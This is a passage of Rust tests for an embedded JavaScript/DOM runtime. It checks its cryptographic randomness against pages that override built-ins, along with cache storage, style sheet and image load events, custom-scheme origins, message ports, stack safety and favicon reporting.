        w.eval("const c = new Array(256).fill(0); for (const x of crypto.getRandomValues(new Uint8Array(65536))) c[x]++; c.reduce((s, n) => s + (n - 256) ** 2 / 256, 0) < 400 && c.every((n) => n > 0)"),
        "true"
    );
    // UUIDs: version 4, variant 10, all different.
    assert_eq!(
        w.eval("const u = new Set(); for (let i = 0; i < 1000; i++) u.add(crypto.randomUUID()); [...u].every((s) => /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(s)) && u.size"),
        "1000"
    );
}

#[test]
fn math_random_is_never_used_for_randomness() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    // Math.random replaced by a spy that throws: crypto still gives its bytes and UUIDs, as do blob: URLs and form
    // boundaries, and the spy is never called. (This test's host, as every host, answers no 'random'.)
    let calls = w.eval(
        "let calls = 0; Math.random = () => { calls++; throw new Error('Math.random'); };
         for (let i = 0; i < 50; i++) { crypto.getRandomValues(new Uint8Array(64)); crypto.getRandomValues(new BigUint64Array(4)); crypto.randomUUID(); }
         URL.createObjectURL(new Blob(['x']));
         new Response(Object.assign(new FormData(), {}));
         calls",
    );
    assert_eq!(calls, "0");
    // Nowhere in the DOM's script, and not the host's 'random' either.
    assert!(!DOM_SOURCE.contains("Math.random"), "Math.random is used in the DOM's script");
    assert!(!DOM_SOURCE.contains("hostCall('random'"));
}

/// Runs an async function's body, the event loop pumped until it settles: its result as JSON, or "ERR …".
fn settle(w: &World, body: &str) -> String {
    w.eval(&format!(
        "globalThis.__done = undefined; (async () => {{ {body} \n}})().then((r) => {{ globalThis.__done = JSON.stringify(r); }}, (e) => {{ globalThis.__done = 'ERR ' + e; }});"
    ));
    let from = std::time::Instant::now();
    for t in 1u32.. {
        let done = w.eval("globalThis.__done === undefined ? '' : 'x' + globalThis.__done");
        if !done.is_empty() {
            return done[1..].to_string();
        }
        w.call("__lily_pump", &t.min(20_000).to_string());
        // (A worker and a picture's decoding are on threads of their own: real time passes now and then, and past the page's
        // twenty seconds until it has come to thirty, on a machine whose processors all have work.)
        if t >= 20_000 && from.elapsed().as_secs() >= 30 {
            break;
        }
        if t % 16 == 0 || t > 20_000 {
            std::thread::sleep(std::time::Duration::from_millis(1));
        }
    }
    panic!("the script never settled");
}

/// A Proxy tells an accessor as one, whether or not it can be configured, through one trap or two, and a value as a value.
/// (QuickJS told it as an undefined value, or threw: an iframe's `location` had no getter.)
#[test]
fn a_proxy_tells_an_accessor_as_one() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let out = w.eval(
        "(() => {
           const say = (o, k) => { const d = Object.getOwnPropertyDescriptor(o, k); return Object.keys(d).map((x) => x + ' ' + (typeof d[x] === 'function' ? d[x].name : d[x])).join(); };
           const plain = { get a() { return 1; }, set a(v) {}, b: 2, get c() { return 3; } };
           Object.defineProperty(plain, 'fixed', { get: function fixed() { return 4; } });
           const trap = { getOwnPropertyDescriptor: (t, k) => Reflect.getOwnPropertyDescriptor(t, k) }, one = new Proxy(plain, trap), two = new Proxy(one, trap);
           return [one, two].flatMap((p) => ['a', 'b', 'c', 'fixed'].map((k) => say(p, k) === say(plain, k) || k + ': ' + say(p, k))).concat(say(one, 'a'), JSON.stringify({ ...two }), Object.hasOwn(one, 'fixed')).join('; ');
         })()",
    );
    assert_eq!(out, "true; true; true; true; true; true; true; true; get get a,set set a,enumerable true,configurable true; {\"a\":1,\"b\":2,\"c\":3}; true");
}

/// The page's cache storage (caches, Cache): responses put and matched again, by URL (its query ignored when asked),
/// listed, deleted; a name opened twice is the same cache; only GET requests over HTTP(S) are stored.
#[test]
fn caches_keep_the_responses_a_page_puts_for_as_long_as_the_page() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("typeof caches + ' ' + Object.prototype.toString.call(caches)"), "object [object CacheStorage]");
    let out = settle(
        &w,
        r#"
        const c = await caches.open('v1');
        const same = (await caches.open('v1')) === c;
        await c.put('https://a.example/x?q=1#frag', new Response('hello', { status: 201, headers: { 'x-k': 'v' } }));
        const hit = await c.match('https://a.example/x?q=1');
        const text = await hit.text();
        const again = await (await c.match('https://a.example/x?q=1')).text();
        const miss = await c.match('https://a.example/x');
        const loose = await c.match('https://a.example/x', { ignoreSearch: true });
        const viaStorage = await caches.match('https://a.example/x?q=1', { cacheName: 'v1' });
        const keys = (await c.keys()).map((r) => r.url);
        let refused = '';
        try { await c.put(new Request('https://a.example/p', { method: 'POST' }), new Response('')); } catch (e) { refused = e.name; }
        const deleted = await c.delete('https://a.example/x?q=1');
        const names = await caches.keys();
        const dropped = await caches.delete('v1');
        return [same, text, again, hit.status, hit.headers.get('x-k'), miss === undefined, loose !== undefined,
          viaStorage !== undefined, keys, refused, deleted, (await c.keys()).length, names, dropped, await caches.has('v1')];
        "#,
    );
    assert_eq!(
        out,
        r#"[true,"hello","hello",201,"v",true,true,true,["https://a.example/x?q=1"],"TypeError",true,0,["v1"],true,false]"#
    );
}

/// An import map a script inserts resolves the imports after it, and a blob: module's source is the page's own bytes:
/// VS Code's workbench (in development) maps each style sheet it imports to a blob: module that adds its <link> so.
/// One with src is not registered.
#[test]
fn an_import_map_a_script_inserts_maps_the_imports_after_it() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"http://site.test/m.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.blobURL = URL.createObjectURL(new Blob([\"globalThis.cssLoaded = 'yes';\"], { type: 'application/javascript' }));
         const external = document.createElement('script'); external.type = 'importmap'; external.src = '/map.json';
         document.body.appendChild(external);
         const s = document.createElement('script'); s.type = 'importmap';
         s.textContent = JSON.stringify({ imports: { 'http://site.test/lib/a.css': blobURL } });
         document.body.appendChild(s);",
    );
    let blob = w.eval("blobURL");
    assert!(blob.starts_with("blob:"), "{blob}");
    assert_eq!(w.call("__lily_resolve_pair", r#"["./a.css","/lib/x.js"]"#), blob, "{:?}", w.host.console);
    assert_eq!(w.call("__lily_resolve_pair", r#"["./b.css","/lib/x.js"]"#), "/lib/b.css");
    assert_eq!(w.call("__lily_module_source", &blob), "globalThis.cssLoaded = 'yes';");
    assert_eq!(settle(&w, "await import(blobURL); return globalThis.cssLoaded;"), r#""yes""#);
}

/// A style sheet link fires load once the host has its file and error when it has none, as Chromium's does: when it is
/// connected with an href, and again when its href changes. rspack's CSS chunk loading waits for it (Fluxer's app never
/// mounted: its chunks' promises stayed pending). A link of another rel, or one with no href, fires nothing.
#[test]
fn a_style_sheet_link_fires_load_or_error() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"http://site.test/m.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.call("__lily_run", "");
    let r = settle(
        &w,
        "const add = (href, rel) => new Promise((resolve) => {
           const l = document.createElement('link');
           l.rel = rel || 'stylesheet';
           if (href !== null) l.href = href;
           l.onload = () => resolve('load');
           l.onerror = () => resolve('error');
           document.body.append(l);
           setTimeout(() => resolve('none'), 50);
         });
         const out = [await add('/sheets/a.css'), await add('sheets/missing.css'), await add('/sheets/a.css', 'icon'), await add(null)];
         const events = [];
         await new Promise((resolve) => {
           const l = document.createElement('link');
           l.rel = 'stylesheet';
           l.href = '/sheets/missing.css';
           l.onerror = () => { events.push('error'); l.href = '/sheets/b.css'; };
           l.onload = () => { events.push('load'); resolve(); };
           document.body.append(l);
         });
         out.push(events.join(' '));
         return out;",
    );
    assert_eq!(r, r#"["load","error","none","none","error load"]"#, "{:?}", w.host.console);
}

/// A style sheet a script adds to a page from the web, its file still on its way: asked for at once, its event sent when
/// it came (an error's when there is none), the page going on meanwhile and its `load` waiting; one there already, or
/// changed for another before it came, as ever.
#[test]
fn an_inserted_sheets_load_waits_for_its_file() {
    let mut w = World::new();
    for (name, coming) in [("a", true), ("missing", true), ("there", false), ("old", true), ("new", false)] {
        w.host.web_scripts.insert(format!("https://net.test/sheets/{name}.css"), (String::new(), coming));
    }
    w.host.web_scripts.insert("https://cdn.test/far.css".into(), (String::new(), true));
    w.call(
        "__lily_load",
        r##"{"href":"https://net.test/app/page","network":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[
         {"i":2,"t":"head","a":{},"c":[
          {"i":3,"t":"script","a":{},"r":"globalThis.said = []; const add = (href) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = href; l.onload = () => said.push(href + ':load'); l.onerror = () => said.push(href + ':error'); document.head.append(l); return l; }; addEventListener('load', () => said.push('window')); setTimeout(() => said.push('timer'), 1); add('/sheets/a.css'); add('../sheets/missing.css'); add('/sheets/there.css'); add('https://cdn.test/far.css'); add('/sheets/old.css').href = '/sheets/new.css'"}]},
         {"i":8,"t":"body","a":{},"c":[]}]}]}}"##,
    );
    let said = |w: &World| w.eval("said.splice(0).join(' ')");
    w.call("__lily_run", "");
    assert_eq!(said(&w), "");
    w.call("__lily_pump", "1000");
    w.call("__lily_pump", "1010");
    assert_eq!(said(&w), "/sheets/there.css:load /sheets/old.css:load timer");
    assert_eq!(w.eval("document.readyState"), "interactive");
    w.host.web_scripts.get_mut("https://net.test/sheets/missing.css").unwrap().1 = false;
    w.host.web_scripts.get_mut("https://cdn.test/far.css").unwrap().1 = false;
    w.call("__lily_pump", "1020");
    assert_eq!(said(&w), "../sheets/missing.css:error https://cdn.test/far.css:load");
    // (The one another took the place of still holds the window's: its file is on its way all the same.)
    w.host.web_scripts.get_mut("https://net.test/sheets/a.css").unwrap().1 = false;
    w.host.web_scripts.get_mut("https://net.test/sheets/old.css").unwrap().1 = false;
    w.call("__lily_pump", "1030");
    assert_eq!(said(&w), "/sheets/a.css:load window");
    // One added once the page has loaded.
    w.host.web_scripts.get_mut("https://net.test/sheets/a.css").unwrap().1 = true;
    w.eval("add('/sheets/a.css')");
    w.call("__lily_pump", "1040");
    assert_eq!(said(&w), "");
    w.host.web_scripts.get_mut("https://net.test/sheets/a.css").unwrap().1 = false;
    w.call("__lily_pump", "1050");
    assert_eq!(said(&w), "/sheets/a.css:load");
    // (Each asked for as a style sheet, its request being one, and nothing else is.)
    let named = |op: &str| w.host.asked.iter().filter(|(o, a)| o == op && a.contains(".css")).map(|(_, a)| a.clone()).collect::<Vec<_>>();
    let (coming, there) = (named("script.coming"), named("resource.exists"));
    assert!(!coming.is_empty() && coming.iter().all(|a| a.matches(".css").count() == a.matches("sheet\\n").count()), "{coming:?}");
    assert!(!there.is_empty() && there.iter().all(|a| a.starts_with("sheet\n")), "{there:?}");
}

/// The links written in the page have their events as those a script adds, before the window's: the `media="print"` whose
/// onload puts it to every medium (which asks the host nothing of a sheet it has not read), the preload whose onload makes
/// it a style sheet (then loaded as one), a missing sheet's error. A sheet says its address and its link's medium as it is.
#[test]
fn the_links_of_the_page_have_their_load_events() {
    let w = World::new();
    let link = |i: u32, more: &str| format!(r##"{{"i":{i},"t":"link","a":{{{more}}},"c":[]}}"##);
    let note = "seen.push(event.type + ' ' + this.id)";
    let head = [
        link(3, &format!(r##""id":"print","rel":"stylesheet","media":"print","href":"/sheets/missing-until-wanted.css","onload":"{note}; this.media='all'; this.onload=null""##)),
        link(4, &format!(r##""id":"ahead","rel":"preload","as":"style","href":"/sheets/b.css","onload":"{note}; this.onload=null; this.rel='stylesheet'""##)),
        link(5, &format!(r##""id":"plain","rel":"stylesheet","href":"/sheets/a.css","onload":"{note}""##)),
        link(6, &format!(r##""id":"gone","rel":"stylesheet","href":"/sheets/missing.css","onload":"{note}","onerror":"{note}""##)),
        link(7, &format!(r##""id":"off","rel":"stylesheet","disabled":"","href":"/sheets/a.css","onload":"{note}""##)),
        link(8, &format!(r##""id":"other","rel":"preload","href":"/sheets/a.css","onload":"{note}""##)),
    ]
    .join(",");
    w.eval("globalThis.seen = [];");
    w.call(
        "__lily_load",
        &format!(
            r##"{{"href":"http://site.test/m.html","document":{{"i":0,"t":"#document","c":[{{"i":1,"t":"html","a":{{}},"c":[{{"i":2,"t":"head","a":{{}},"c":[{head}]}},{{"i":9,"t":"body","a":{{}},"c":[]}}]}}]}}}}"##
        ),
    );
    w.eval("addEventListener('load', () => seen.push('window'));");
    w.call("__lily_run", "");
    let r = settle(
        &w,
        "await new Promise((r) => setTimeout(r, 30));
         const first = seen.join();
         document.getElementById('off').removeAttribute('disabled');
         await new Promise((r) => setTimeout(r, 30));
         return [first, seen.slice(-1)[0], [...document.styleSheets].slice(0, 2).map((s) => s.href + ' ' + s.media.mediaText)];",
    );
    assert_eq!(
        r,
        r#"["load print,load ahead,load plain,error gone,window","load off",["http://site.test/sheets/missing-until-wanted.css all","http://site.test/sheets/b.css "]]"#,
        "{:?}",
        w.host.console
    );
}

/// An http page's image of its own origin is asked of the host by its path in the site (/img/a.png), as the page's
/// other files: the host serves the site's files by path, and says it has none for one it lacks (the image's error).
/// (Asking by the whole address is for the pages of an Electron app's own scheme only; an http page's images were asked
/// so for a while, the host knew none of them, and a missing one loaded.)
#[test]
fn an_http_page_asks_for_its_own_origin_images_by_their_path() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"http://site.test/m.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.call("__lily_run", "");
    let r = settle(
        &w,
        "const add = (src) => new Promise((resolve) => {
           const img = document.createElement('img');
           img.onload = () => resolve('load');
           img.onerror = () => resolve('error');
           img.src = src;
           document.body.append(img);
           setTimeout(() => resolve('none'), 50);
         });
         return [await add('/img/a.png'), await add('img/missing.png'), await add('http://site.test/img/missing.png')];",
    );
    assert_eq!(r, r#"["load","error","error"]"#, "{:?}", w.host.console);
}

/// A scheme the host's app registered as standard (`standardSchemes` in the first __lily_load: an Electron app's
/// `protocol.registerSchemesAsPrivileged`) gives its addresses a tuple origin, as Chromium does, so that a page of one
/// changes its path through the history API within its origin (Fluxer's router replaces fluxer-app://app/channels/@me by
/// /login) and not into another host. Another custom scheme keeps an opaque origin; a page of a secure scheme is a secure
/// context when the host says so.
#[test]
fn a_standard_scheme_has_an_origin_of_its_own() {
    let w = World::new();
    w.call(
        "__lily_load",
        r##"{"href":"app-std://app/channels/me","standardSchemes":["app-std","Bad Scheme",7],"secureContext":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##,
    );
    w.call("__lily_run", "");
    let r = settle(
        &w,
        "const out = [location.origin, new URL('app-std://app:8/x').origin, new URL('app-other://h/x').origin, new URL('app-std:no-host').origin];
         history.replaceState({ a: 1 }, '', '/login?redirect=1');
         out.push(location.href, JSON.stringify(history.state));
         history.pushState(null, '', 'app-std://app/next');
         out.push(location.href);
         try { history.replaceState(null, '', 'app-std://other/'); out.push('allowed'); } catch (e) { out.push(e.name); }
         out.push(isSecureContext, typeof crypto.subtle);
         return out;",
    );
    assert_eq!(
        r,
        r#"["app-std://app","app-std://app:8","null","null","app-std://app/login?redirect=1","{\"a\":1}","app-std://app/next","SecurityError",true,"object"]"#,
        "{:?}",
        w.host.console
    );
}

/// window.postMessage hands the page's listener the ports its transfer list names (`e.ports`), in either form
/// (`(message, origin, transfer)`, `(message, { targetOrigin, transfer })`): an Electron preload gives its page the
/// MessagePorts the main process sent so (VS Code's ipcMessagePort.acquire). Each port is itself, still entangled.
#[test]
fn window_post_message_hands_over_the_ports_it_transfers() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    let r = settle(
        &w,
        "const a = new MessageChannel(), b = new MessageChannel(), got = [];
         const both = new Promise((r) => window.addEventListener('message', (e) => {
           got.push([e.data, e.ports.length, e.ports[0] === a.port2 || e.ports[0] === b.port2]);
           if (got.length === 2) r();
         }));
         window.postMessage('first', '*', [a.port2]);
         window.postMessage({ n: 2 }, { targetOrigin: '*', transfer: [b.port2] });
         await both;
         const plain = await new Promise((r) => { window.addEventListener('message', (e) => r(e.ports.length), { once: true }); window.postMessage('none', '*'); });
         const echoed = await new Promise((r) => { a.port2.onmessage = (e) => r(e.data); a.port1.postMessage('through'); });
         return [got, plain, echoed];",
    );
    // (The first listener hears the third message too: no ports.)
    assert_eq!(r, r#"[[["first",1,true],[{"n":2},1,true],["none",0,false]],0,"through"]"#);
}

/// The audit's probes (2026-11-25): a page replaces built-ins after a library took getRandomValues and randomUUID
/// (as the uuid package does); they still give the system's bytes, keep the quota, and a version 4 UUID.
#[test]
fn a_page_that_replaces_built_ins_still_gets_the_systems_randomness() {
    let probe = |setup: &str| {
        let w = World::new();
        w.call("__lily_load", PAGE);
        w.eval(&format!(
            "var g = crypto.getRandomValues.bind(crypto), u = crypto.randomUUID.bind(crypto), O = Uint8Array, TA = Object.getPrototypeOf(O.prototype);
             var v4 = /^[0-9a-f]{{8}}-[0-9a-f]{{4}}-4[0-9a-f]{{3}}-[89ab][0-9a-f]{{3}}-[0-9a-f]{{12}}$/, test = RegExp.prototype.test;
             var a = new O(32), big = new O(65537), f64 = new Float64Array(2);
             {setup}
             var r, q, v, t;
             try {{ const b = g(a); let nonzero = false; for (let i = 0; i < 32; i++) if (a[i] !== 0) nonzero = true; r = b === a && nonzero ? 'random' : 'zeros'; }} catch (e) {{ r = 'threw ' + e.name; }}
             try {{ g(big); q = 'no quota'; }} catch (e) {{ q = e.name; }}
             try {{ v = test.call(v4, u()) ? 'v4' : 'bad'; }} catch (e) {{ v = 'threw ' + e.name; }}
             try {{ g(f64); t = 'filled'; }} catch (e) {{ t = e.name; }}
             r + ',' + q + ',' + v + ',' + t"
        ))
    };
    let expected = "random,QuotaExceededError,v4,TypeMismatchError";
    let setups = [
        // P5: the typed arrays' getters (zeros, and the quota got round).
        "Object.defineProperty(TA, 'byteLength', { get: () => 0, configurable: true });",
        "Object.defineProperty(TA, 'byteOffset', { get: () => 1e9, configurable: true }); Object.defineProperty(TA, 'length', { get: () => 0, configurable: true });",
        "Object.defineProperty(TA, 'buffer', { get: () => new ArrayBuffer(0), configurable: true });",
        "Object.defineProperty(TA, Symbol.toStringTag, { get: () => 'Uint8Array', configurable: true });",
        // P7, P8, P9, P12: globals and prototype methods.
        "globalThis.Uint8Array = function () { return new O(0); };",
        "TA.set = function () {};",
        "String.fromCharCode = () => 'fixed';",
        "Array.prototype.includes = () => true; String.prototype.indexOf = () => -1; String.prototype.slice = () => '';",
        // P6: an accessor on Array.prototype[0] (the native result array is made with own properties).
        "Object.defineProperty(Array.prototype, 0, { get() { return new ArrayBuffer(32); }, set() {}, configurable: true });",
        // The crypto object's own methods replaced do not change what was taken before.
        "crypto.getRandomValues = (x) => x; crypto.randomUUID = () => 'fixed';",
        // (last: the joined probe replaces the globals after the prototypes)
        "globalThis.String = () => '0';",
        "Reflect.apply = () => undefined; Function.prototype.apply = () => undefined;",
    ];
    for setup in setups {
        assert_eq!(probe(setup), expected, "{setup}");
    }
    assert_eq!(probe(&setups.join("\n")), expected, "all at once");
}

#[test]
fn the_native_result_never_goes_through_a_pages_setter() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    // A setter on Array.prototype[0] that would see (and steal) the result, and call crypto back in the middle.
    let r = w.eval(
        "let seen = 0; Object.defineProperty(Array.prototype, 0, { set(v) { seen++; crypto.randomUUID(); }, get() { return undefined; }, configurable: true });
         const a = crypto.getRandomValues(new Uint8Array(16)); const u = crypto.randomUUID();
         delete Array.prototype[0];
         seen + ',' + u.length + ',' + a.some((x) => x !== 0)",
    );
    assert_eq!(r, "0,36,true");
}

#[test]
fn a_failing_system_generator_throws_an_operation_error_and_leaves_the_array_as_it_was() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    crate::crypto::FAIL_RANDOM.with(|f| f.set(true));
    let r = w.eval(
        "const a = new Uint8Array(16).fill(0xab); let e1, e2, e3;
         try { crypto.getRandomValues(a); e1 = 'none'; } catch (e) { e1 = e.name; }
         try { crypto.randomUUID(); e2 = 'none'; } catch (e) { e2 = e.name; }
         try { URL.createObjectURL(new Blob(['x'])); e3 = 'none'; } catch (e) { e3 = e.name; }
         [e1, e2, e3, a.every((x) => x === 0xab)].join()",
    );
    crate::crypto::FAIL_RANDOM.with(|f| f.set(false));
    assert_eq!(r, "OperationError,OperationError,OperationError,true");
    assert_eq!(w.eval("crypto.getRandomValues(new Uint8Array(16)).some((x) => x !== 0)"), "true");
}

#[test]
fn a_shared_array_buffer_is_refused_and_blob_urls_and_form_boundaries_use_the_systems_uuid() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    assert_eq!(
        w.eval("typeof SharedArrayBuffer !== 'function' ? 'TypeError' : (() => { try { crypto.getRandomValues(new Uint8Array(new SharedArrayBuffer(8))); return 'filled'; } catch (e) { return e.name; } })()"),
        "TypeError"
    );
    // window.crypto replaced by the page: blob: URLs still get distinct UUIDs of the system's.
    assert_eq!(
        w.eval("crypto.randomUUID = () => 'fixed'; const a = URL.createObjectURL(new Blob(['a'])), b = URL.createObjectURL(new Blob(['b'])); a !== b && /\\/[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(a)"),
        "true"
    );
}

#[test]
fn a_worker_and_an_iframe_get_the_systems_randomness() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // A worker (its realm shares the page's crypto): its Math.random a spy that throws, its typed arrays' getters replaced.
    let r = settle(
        &w,
        "const code = `Math.random = () => { throw new Error('Math.random'); };
           Object.defineProperty(Object.getPrototypeOf(Uint8Array.prototype), 'byteLength', { get: () => 0 });
           onmessage = () => { const a = crypto.getRandomValues(new Uint8Array(16)); let nonzero = false; for (let i = 0; i < 16; i++) if (a[i]) nonzero = true;
             postMessage([nonzero, /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(crypto.randomUUID()), a instanceof Uint8Array]); };`;
         const worker = new Worker(URL.createObjectURL(new Blob([code], { type: 'text/javascript' })));
         return await new Promise((resolve) => { worker.onmessage = (e) => resolve(e.data); worker.postMessage(1); });",
    );
    assert_eq!(r, "[true,true,true]");
    // An iframe, its page run here or not (frameScripts): its crypto (its realm's own either way), its built-ins replaced.
    for frame_scripts in [false, true] {
        let w = World::new();
        w.call("__lily_load", &PAGE.replace("\"name\":\"frame\"", &format!("\"name\":\"frame\",\"frameScripts\":{frame_scripts}")));
        w.call("__lily_run", "");
        let r = settle(
            &w,
            "const f = document.createElement('iframe'); f.srcdoc = '<p>x'; document.body.appendChild(f);
             await new Promise((r) => setTimeout(r, 10));
             const c = f.contentWindow;
             c.Math.random = () => { throw new Error('Math.random'); };
             c.Object.defineProperty(c.Object.getPrototypeOf(c.Uint8Array.prototype), 'byteLength', { get: () => 0, configurable: true });
             const a = c.crypto.getRandomValues(new c.Uint8Array(16)); let nonzero = false; for (let i = 0; i < 16; i++) if (a[i]) nonzero = true;
             return [c.crypto === crypto, nonzero, /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(c.crypto.randomUUID())];",
        );
        assert_eq!(r, "[false,true,true]", "frameScripts {frame_scripts}");
    }
}

/// The counter-check of the audit (C1): a view that tracks a resizable buffer's length is filled over its length as it
/// is now (QuickJS's internal length is not kept up to date on a resize), its quota on that length.
#[test]
fn a_view_of_a_resizable_buffer_is_filled_over_its_length_as_it_is_now() {
    // (V8 makes no resizable buffer in a world with a memory limit: it would reserve it outside the world's allocator)
    let w = if cfg!(feature = "v8") { World::with_memory(0) } else { World::new() };
    w.call("__lily_load", PAGE);
    let r = w.eval(
        "const out = [];
         const all = (a, from) => { for (let i = from; i < a.length; i++) if (a[i] !== 0 && i >= a.length - 8) return true; return false; };
         const filled = (a) => { let zeros = 0; for (let i = 0; i < a.length; i++) if (a[i] === 0) zeros++; return zeros < a.length / 8 + 4; };
         // Grown from 8 to 32 bytes: all 32 filled.
         let rab = new ArrayBuffer(8, { maxByteLength: 100000 }); let v = new Uint8Array(rab); rab.resize(32);
         crypto.getRandomValues(v); out.push(v.length, filled(v) && all(v, 0));
         // Grown past the quota: QuotaExceededError.
         rab.resize(70000); try { crypto.getRandomValues(v); out.push('filled'); } catch (e) { out.push(e.name); }
         // Shrunk from 32 to 8: its 8 bytes filled, no error.
         rab = new ArrayBuffer(32, { maxByteLength: 64 }); v = new Uint8Array(rab); rab.resize(8);
         try { crypto.getRandomValues(v); out.push(v.length, filled(v)); } catch (e) { out.push(e.name); }
         // A length-tracking view with an offset, grown: from its offset to the end, the bytes before it untouched.
         rab = new ArrayBuffer(8, { maxByteLength: 64 }); v = new Uint32Array(rab, 4); rab.resize(40);
         crypto.getRandomValues(v); const bytes = new Uint8Array(rab);
         out.push(v.length, bytes[0] === 0 && bytes[1] === 0 && bytes[2] === 0 && bytes[3] === 0, filled(new Uint8Array(rab, 4)));
         // Shrunk below its offset (out of bounds): nothing to fill, no error.
         rab.resize(2); try { crypto.getRandomValues(v); out.push('none'); } catch (e) { out.push(e.name); }
         out.join()",
    );
    assert_eq!(r, "32,true,QuotaExceededError,8,true,9,true,true,none");
}

#[test]
fn a_form_boundary_throws_too_when_the_system_generator_fails() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    crate::crypto::FAIL_RANDOM.with(|f| f.set(true));
    let r = w.eval("const fd = new FormData(); fd.append('a', 'b'); try { new Response(fd); 'made'; } catch (e) { e.name; }");
    crate::crypto::FAIL_RANDOM.with(|f| f.set(false));
    assert_eq!(r, "OperationError");
    assert_eq!(w.eval("const f = new FormData(); f.append('a', 'b'); typeof new Response(f)"), "object");
}

#[test]
fn deep_subtrees_and_endless_recursion_never_overflow_a_small_stack() {
    // The audit of 2026-11-25, N4: on a thread of 1 MiB, a subtree a script nests thousands deep overflowed the stack in
    // the DOM's walks (inserting it, its record, its innerHTML), and a script recursing without end ended the host: the
    // stack QuickJS may take now leaves the host its margin (lilyjs.c, enter), and those walks go from a stack.
    std::thread::Builder::new()
        .stack_size(1 << 20)
        .spawn(|| {
            let w = World::new();
            w.call("__lily_load", PAGE);
            w.call("__lily_run", "");
            w.call("__lily_mutations", "");
            w.eval("{ const top = document.createElement('div'); let at = top; for (let i = 1; i < 3000; i++) { const d = document.createElement('div'); at.appendChild(d); at = d; } at.textContent = 'deep'; document.body.appendChild(top); }");
            let records = w.call("__lily_mutations", "");
            assert!(records.contains("\"x\":\"deep\""), "{}", &records[..200.min(records.len())]);
            assert_eq!(w.eval("String(document.body.innerHTML.length > 3000 * 11)"), "true");
            assert_eq!(w.eval("let copy; try { copy = document.body.lastElementChild.cloneNode(true); 'cloned' } catch (e) { 'clone: ' + e }"), "cloned");
            assert_eq!(w.eval("try { String(copy.querySelectorAll('div').length) } catch (e) { 'qsa: ' + e }"), "2999");
            assert_eq!(w.eval("function f(n) { return f(n + 1) + 1 } let r; try { f(0) } catch (e) { r = e.constructor.name } r"), "RangeError");
        })
        .unwrap()
        .join()
        .unwrap();
}

/// The window's title is the top realm's: an iframe whose scripts run in a realm of their own (frameScripts) sets its
/// document's title, and the host hears nothing of it (the audit's N4).
#[test]
fn an_iframes_realm_says_nothing_of_the_windows_title() {
    let w = World::new();
    w.call("__lily_load", &PAGE.replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true"));
    w.call("__lily_run", "");
    let before = w.host.titles.len();
    let r = settle(
        &w,
        "const f = document.createElement('iframe');
         f.srcdoc = '<title>Bank</title><script>document.title = \"Bank login\"</script><p>x';
         document.body.appendChild(f);
         await new Promise((r) => setTimeout(r, 20));
         return f.contentDocument.title;",
    );
    assert_eq!(r, "\"Bank login\"");
    assert_eq!(w.host.titles.len(), before, "{:?}", w.host.titles);
}

/// The page's icons, for the tab that shows it: those it names, whole addresses, again when a script changes them; the
/// site's /favicon.ico when it names none; nothing of an iframe's.
#[test]
fn the_pages_icons_are_said_to_the_host() {
    const HEAD: &str = r##""t":"head","a":{},"c":[]"##;
    let page = |href: &str, links: &str| {
        let head = format!(r##""t":"head","a":{{}},"c":[{links}]"##);
        PAGE.replace("file:///site/page.html", href).replace(HEAD, &head)
    };
    assert!(PAGE.contains(HEAD));
    let w = World::new();
    w.call(
        "__lily_load",
        &page(
            "https://a.test/deep/page.html",
            r##"{"i":90,"t":"link","a":{"rel":"stylesheet","href":"icon.css"},"c":[]},{"i":91,"t":"link","a":{"rel":"Shortcut ICON","href":" ../i.png "},"c":[]},
                {"i":92,"t":"link","a":{"rel":"icon","href":"javascript:1"},"c":[]},{"i":93,"t":"link","a":{"rel":"icon","href":"data:image/png,x"},"c":[]}"##,
        ),
    );
    w.call("__lily_run", "");
    assert_eq!(w.host.icons, [r#"["https://a.test/i.png","data:image/png,x"]"#]);
    // A script's: one more, another address, one that goes; an iframe's document has its own.
    let r = settle(
        &w,
        "const l = document.createElement('link'); l.rel = 'icon'; l.href = '/new.svg'; document.head.append(l);
         await new Promise((r) => setTimeout(r, 20));
         document.querySelector('[rel=\"Shortcut ICON\"]').href = 'https://b.test/b.ico';
         await new Promise((r) => setTimeout(r, 20));
         const f = document.createElement('iframe'); f.srcdoc = '<link rel=icon href=/frame.ico>'; document.body.append(f);
         await new Promise((r) => setTimeout(r, 20));
         return 'done';",
    );
    assert_eq!(r, "\"done\"");
    assert_eq!(w.host.icons[1..], [r#"["https://a.test/i.png","data:image/png,x","https://a.test/new.svg"]"#, r#"["https://b.test/b.ico","data:image/png,x","https://a.test/new.svg"]"#]);
    // None named: the site's own, of a site only.
